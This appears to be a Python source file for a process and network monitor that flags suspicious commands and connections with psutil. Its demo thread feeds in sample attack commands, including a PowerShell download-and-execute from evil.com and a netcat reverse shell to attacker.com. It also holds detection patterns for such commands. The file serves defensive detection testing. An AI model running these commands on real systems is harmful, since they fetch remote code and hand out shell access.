#!/usr/bin/env python3

import os
import sys
import time
import psutil
import subprocess
import threading
import re
from typing import Callable, Set, Optional
from threading import Event
from config import Config

#system monitoring class tracking commands and urls
class SystemMonitor:

#system initialization function
    def __init__(self, event_callback: Callable[[str, str], None]):
        self.event_callback = event_callback
        self.config = Config()
        self.monitored_processes: Set[int] = set()
        self.running = False
        self.last_process_scan = 0
        self.known_processes: Set[int] = set()
        try:
            for proc in psutil.process_iter(['pid']):
                self.known_processes.add(proc.info['pid'])
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            pass
#boots up the monitoring process
    def start_monitoring(self, running_event: Event):
        self.running = True
        print("[INFO] System monitoring started")

        threads = [
            threading.Thread(target=self._monitor_processes, args=(running_event,)),
            threading.Thread(target=self._monitor_network_connections, args=(running_event,)),
            threading.Thread(target=self._simulate_command_monitoring, args=(running_event,))
        ]

        for thread in threads:
            thread.daemon = True
            thread.start()

        # Wait for threads to complete
        for thread in threads:
            thread.join()

#monitoring stop
    def stop_monitoring(self):

        self.running = False
        print("[INFO] System monitoring stopped")

#monitoring processes for suspicious activity
    def _monitor_processes(self, running_event: Event):
        while running_event.is_set() and self.running:
            try:
                current_time = time.time()

                # Scan for new processes periodically
                if current_time - self.last_process_scan > self.config.PROCESS_CHECK_INTERVAL:
                    self._scan_for_new_processes()
                    self.last_process_scan = current_time

                time.sleep(0.5)

            except Exception as e:
                print(f"[ERROR] Process monitoring error: {e}")
                time.sleep(1)

#scanning for new processes and analyzing
    def _scan_for_new_processes(self):
        try:
            current_processes = set()

            for proc in psutil.process_iter(['pid', 'name', 'cmdline', 'create_time']):
                try:
                    proc_info = proc.info
                    pid = proc_info['pid']
                    current_processes.add(pid)

                    # Check if this is a new process
                    if pid not in self.known_processes:
                        self._analyze_new_process(proc_info)

                except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                    continue
            self.known_processes = current_processes

        except Exception as e:
            print(f"[ERROR] Process scan error: {e}")

#analyzing new process
    def _analyze_new_process(self, proc_info: dict):
        try:
            cmdline = proc_info.get('cmdline', [])
            if not cmdline:
                return

            full_command = ' '.join(cmdline)

            proc_name = proc_info.get('name', '').lower()
            if self._is_system_process(proc_name):
                return

            if self._is_interesting_command(full_command):
                self.event_callback('command', full_command)

        except Exception as e:
            print(f"[ERROR] Process analysis error: {e}")

#check whether process is related to system
    def _is_system_process(self, proc_name: str) -> bool:
        system_processes = {
            'kernel_task', 'launchd', 'syslogd', 'kextd', 'mds', 'mdworker',
            'WindowServer', 'loginwindow', 'Dock', 'Finder', 'Safari',
            'chrome.exe', 'firefox.exe', 'explorer.exe', 'winlogon.exe',
            'dwm.exe', 'csrss.exe', 'services.exe', 'lsass.exe', 'svchost.exe'
        }
        return any(sys_proc in proc_name for sys_proc in system_processes)

#check if command is interesting for analyzing
    def _is_interesting_command(self, command: str) -> bool:
        if len(command.strip()) < 5:
            return False

        interesting_patterns = [
            r'powershell', r'cmd', r'bash', r'sh', r'python', r'perl', r'ruby',
            r'curl', r'wget', r'nc', r'netcat', r'ssh', r'scp', r'ftp',
            r'download', r'invoke', r'execute', r'run', r'start'
        ]

        command_lower = command.lower()
        return any(re.search(pattern, command_lower) for pattern in interesting_patterns)

#monitor network connection towards suspicious urls
    def _monitor_network_connections(self, running_event: Event):
        while running_event.is_set() and self.running:
            try:
                self._check_network_connections()
                time.sleep(2.0)

            except Exception as e:
                print(f"[ERROR] Network monitoring error: {e}")
                time.sleep(1)

#check current network connections
    def _check_network_connections(self):
        try:
            connections = psutil.net_connections(kind='inet')

            for conn in connections:
                if conn.raddr and conn.status == psutil.CONN_ESTABLISHED:
                    remote_ip = conn.raddr.ip
                    remote_port = conn.raddr.port

                    if self._is_suspicious_connection(remote_ip, remote_port):
                        url = f"http://{remote_ip}:{remote_port}"
                        self.event_callback('url', url)

        except (psutil.AccessDenied, Exception) as e:
            pass

#check connection for suspicion
    def _is_suspicious_connection(self, ip: str, port: int) -> bool:
        if ip.startswith(('127.', '10.', '192.168.', '172.')):
            return False

        common_ports = {80, 443, 22, 21, 25, 53, 110, 143, 993, 995}
        if port in common_ports:
            return False

        return True

#stimulating command monitoring
    def _simulate_command_monitoring(self, running_event: Event):
        print("[DEBUG] Simulated monitoring thread started")
        time.sleep(5)

        demo_commands = [
            'ls -la /home/user',
            'cd /tmp',
            'python script.py',
            'git status',
            'npm install',

            'powershell -nop -w hidden -c "echo suspicious"',
            'curl -s http://suspicious-domain.tk/script.sh',
            'python -c "import socket; print(\'network code\')"',

            'powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring(\'http://evil.com/script.ps1\'))"',
            'nc -e /bin/sh attacker.com 4444'
        ]

        demo_urls = [
            'https://www.google.com/search?q=python',
            'https://github.com/user/repo',
            'https://stackoverflow.com/questions',

            'http://suspicious-domain.tk/download.php',
            'https://bit.ly/suspicious_link',
            'http://192.168.1.100:8080/payload.exe',

            'http://malware-samples.com/payload.exe',
            'https://pastebin.com/raw/malicious_script'
        ]

        counter = 0
        while running_event.is_set() and self.running and counter < len(demo_commands + demo_urls):
            try:
                if counter < len(demo_commands):
                    if counter % 2 == 0:  # Send some commands
                        self.event_callback('command', demo_commands[counter % len(demo_commands)])
                    else:  # Send some URLs
                        url_index = counter % len(demo_urls)
                        self.event_callback('url', demo_urls[url_index])

                counter += 1
                time.sleep(15 + (counter % 15))

            except Exception as e:
                print(f"[ERROR] Simulation error: {e}")
                time.sleep(5)

#class for enhancing watcher for detailed monitoring
class ProcessWatcher:


    def __init__(self):
        self.watched_processes = {}
        self.suspicious_patterns = [
            r'powershell.*-enc',
            r'cmd.*echo.*\|',
            r'python.*-c.*socket',
            r'nc.*-e',
            r'bash.*-i.*>&'
        ]

#watching specific processes for suspicious activity
    def watch_process(self, pid: int) -> Optional[dict]:

        try:
            proc = psutil.Process(pid)
            proc_info = {
                'pid': pid,
                'name': proc.name(),
                'cmdline': ' '.join(proc.cmdline()),
                'ppid': proc.ppid(),
                'username': proc.username(),
                'create_time': proc.create_time(),
                'cpu_percent': proc.cpu_percent(),
                'memory_percent': proc.memory_percent()
            }

            if self._is_suspicious_process(proc_info):
                return proc_info

        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
            pass

        return None

#check process info for suspicious data
    def _is_suspicious_process(self, proc_info: dict) -> bool:
        cmdline = proc_info.get('cmdline', '').lower()

        for pattern in self.suspicious_patterns:
            if re.search(pattern, cmdline, re.IGNORECASE):
                return True

        if proc_info.get('cpu_percent', 0) > 80 or proc_info.get('memory_percent', 0) > 50:
            return True

        return False